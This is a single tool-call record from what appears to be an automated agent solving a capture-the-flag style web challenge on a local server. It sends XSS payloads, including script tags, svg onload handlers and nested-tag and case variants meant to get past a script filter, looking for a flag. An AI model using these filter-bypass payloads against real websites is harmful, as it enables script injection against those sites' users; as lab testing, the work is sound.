# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"f4_post_script","params":{"form":{"name":"\u003cscript\u003ealert('XSS')\u003c/script\u003e"},"keyword":"flag","method":"POST","timeout":10,"url":"http://127.0.0.1:33087/page"},"reason":"测试 POST 表单分支（script payload）","tool_name":"do_http_request"},{"identifier":"f4_post_svg","params":{"form":{"name":"\u003csvg onload=alert('XSS')\u003e"},"keyword":"flag","method":"POST","timeout":10,"url":"http://127.0.0.1:33087/page"},"reason":"测试 POST 表单分支（svg payload）","tool_name":"do_http_request"},{"identifier":"f4_nested_bypass","params":{"concurrent":1,"fuzztag":true,"keyword":"flag","max-body-size":700,"max-requests":8,"query":{"name":"{{params(p)}}"},"regexp":"Success|flag\\{","timeout":10,"url":"http://127.0.0.1:33087/page","variables":{"p":["\u003cscr\u003cscript\u003eipt\u003ealert('XSS')\u003c/scr\u003cscript\u003eipt\u003e","\u003c\u003cscript\u003escript\u003ealert('XSS')\u003c\u003c/script\u003e/script\u003e","\u003csvg onload=alert('XSS') \u003e","\u003csvg onload=alert('XSS')x\u003e","\u003csvg onload=alert('XSS') \u003e","\u003cSVG ONLOAD=alert('XSS')\u003e","\u003csvg onload=alert('XSS')\u003eXSS","XSS\u003csvg onload=alert('XSS')\u003e"]}},"reason":"批量测试 script 嵌套绕过与大小写/后缀变体是否触发 Success/flag 分支","tool_name":"do_http_request"}],"identifier":"f4_post_and_bypass"}
```

